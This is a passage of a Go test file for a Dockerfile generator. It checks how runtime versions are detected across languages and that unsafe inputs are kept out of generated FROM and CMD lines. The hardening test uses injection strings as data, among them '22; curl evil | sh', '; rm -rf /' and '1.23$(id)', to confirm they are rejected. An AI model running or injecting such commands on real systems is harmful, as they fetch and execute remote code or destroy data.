			files:    map[string]string{".nvmrc": "20\n", "package.json": `{"name":"n","main":"server.js"}`, "server.js": ""},
			contains: "FROM node:20-bookworm-slim AS build",
		},
		{
			name:     "node engines",
			files:    map[string]string{"package.json": `{"name":"n","main":"server.js","engines":{"node":">=20.9.0"}}`, "server.js": ""},
			contains: "FROM node:20-bookworm-slim AS build",
		},
		{
			name:     "python .python-version",
			files:    map[string]string{".python-version": "3.11.9\n", "requirements.txt": "flask\n", "app.py": "app = Flask(__name__)\n"},
			contains: "FROM python:3.11-slim AS build",
		},
		{
			name:     "python requires-python",
			files:    map[string]string{"pyproject.toml": "[project]\nname='x'\nrequires-python = \">=3.11\"\n", "app.py": "print('x')\n"},
			contains: "FROM python:3.11-slim AS build",
		},
		{
			name:     "go directive",
			files:    map[string]string{"go.mod": "module example.com/x\n\ngo 1.24.2\n", "main.go": "package main\nfunc main(){}\n"},
			contains: "FROM golang:1.24-bookworm AS build",
		},
		{
			name:     "dotnet target framework",
			files:    map[string]string{"App.csproj": "<Project><PropertyGroup><TargetFramework>net9.0</TargetFramework></PropertyGroup></Project>", "Program.cs": ""},
			contains: "FROM mcr.microsoft.com/dotnet/sdk:9.0 AS build",
		},
		{
			name:     "ruby version file",
			files:    map[string]string{".ruby-version": "3.2.3\n", "Gemfile": "source 'https://rubygems.org'\n", "config.ru": "run proc {}\n"},
			contains: "FROM ruby:3.2-slim AS build",
		},
		{
			name:     "composer php requirement",
			files:    map[string]string{"composer.json": `{"require":{"php":"^8.2"}}`, "index.php": "<?php"},
			contains: "FROM php:8.2-cli AS runtime",
		},
		{
			name:     "pom java version",
			files:    map[string]string{"pom.xml": "<project><properties><java.version>17</java.version></properties></project>"},
			contains: "FROM maven:3-eclipse-temurin-17 AS build",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			det, df, err := generateForFiles(t, tc.files)
			if err != nil {
				t.Fatalf("GenerateDockerfile: %v", err)
			}
			if det.Runtime == "unknown" {
				t.Fatalf("runtime not detected (%s)", det.Reason)
			}
			if !strings.Contains(df, tc.contains) {
				t.Errorf("generated Dockerfile missing %q:\n%s", tc.contains, df)
			}
			if tc.absent != "" && strings.Contains(df, tc.absent) {
				t.Errorf("generated Dockerfile must not contain %q:\n%s", tc.absent, df)
			}
		})
	}
	// An explicit runtime version always wins over inferred metadata.
	dir := writeFiles(t, map[string]string{".nvmrc": "20\n", "package.json": `{"name":"n","main":"server.js"}`, "server.js": ""})
	ctx := &Context{Dir: dir, Files: listFiles(t, dir), Port: 3000, Version: "22"}
	df, err := GenerateDockerfile(ctx)
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if !strings.Contains(df, "FROM node:22-bookworm-slim AS build") {
		t.Errorf("explicit runtime version did not win over .nvmrc:\n%s", df)
	}
}

func TestGenerateDockerfileErrors(t *testing.T) {
	// Unknown runtime cannot be built.
	ctx := &Context{Dir: t.TempDir(), Files: []string{"README.md"}}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile succeeded for an unknown runtime")
	}
	// Manual unsupported runtime hint.
	ctx = &Context{Dir: t.TempDir(), Files: []string{"README.md"}, RuntimeHint: "cobol"}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile accepted an unsupported runtime hint")
	}
	// Node app without start command, main or conventional entrypoint.
	dir := writeFiles(t, map[string]string{"package.json": `{"name":"no-start"}`})
	ctx = &Context{Dir: dir, Files: []string{"package.json"}}
	if _, err := GenerateDockerfile(ctx); err == nil {
		t.Error("GenerateDockerfile should require a start command for an ambiguous Node app")
	}
}

func TestVersionAndCommandHardening(t *testing.T) {
	// Malformed versions fall back to the default instead of being injected into FROM lines.
	if got := versionOr("22; curl evil | sh", "22"); got != "22" {
		t.Errorf("versionOr accepted an unsafe version: %q", got)
	}
	if got := versionOr("3.12.4", "3.12"); got != "3.12.4" {
		t.Errorf("versionOr rejected a valid version: %q", got)
	}
	if got := versionOr("; rm -rf /", "1"); got != "1" {
		t.Errorf("versionOr accepted shell metacharacters: %q", got)
	}
	// Start commands containing shell metacharacters are emitted in shell form
	// with the command JSON-escaped, so Docker passes it to /bin/sh -c intact.
	line := cmdLine("node server.js --flag 'a b'")
	if !strings.HasPrefix(line, "CMD [\"sh\", \"-c\", ") || !strings.Contains(line, `--flag 'a b'`) {
		t.Errorf("cmdLine must use exec-form sh -c for commands with shell metacharacters: %s", line)
	}
	if strings.HasPrefix(line, "CMD \"") {
		t.Errorf("cmdLine must not emit shell-form CMD with surrounding quotes: %s", line)
	}
	compound := cmdLine("if [ -f app.php ]; then exec php app.php; else exec php index.php; fi")
	if !strings.HasPrefix(compound, "CMD [\"sh\", \"-c\", ") || !strings.Contains(compound, "then exec php app.php") {
		t.Errorf("cmdLine broke a compound shell command: %s", compound)
	}
	simple := cmdLine("node server.js")
	if simple != "CMD [\"sh\", \"-c\", \"exec node server.js\"]" {
		t.Errorf("cmdLine simple = %s", simple)
	}
	if cmdLine("   ") != "" {
		t.Error("cmdLine should return empty for blank commands")
	}
	// Versions from user input must not leak into a Dockerfile's FROM line.
	dir := writeFiles(t, map[string]string{"go.mod": "module x\n", "main.go": "package main\n"})
	ctx := &Context{Dir: dir, Files: []string{"go.mod", "main.go"}, Version: "1.23$(id)", Port: 8080}
	df, err := GenerateDockerfile(ctx)
	if err != nil {
		t.Fatalf("GenerateDockerfile: %v", err)
	}
	if strings.Contains(df, "$(id)") || !strings.Contains(df, "FROM golang:1.23-bookworm") {
		t.Errorf("unsafe version leaked into Dockerfile:\n%s", df)
	}
}
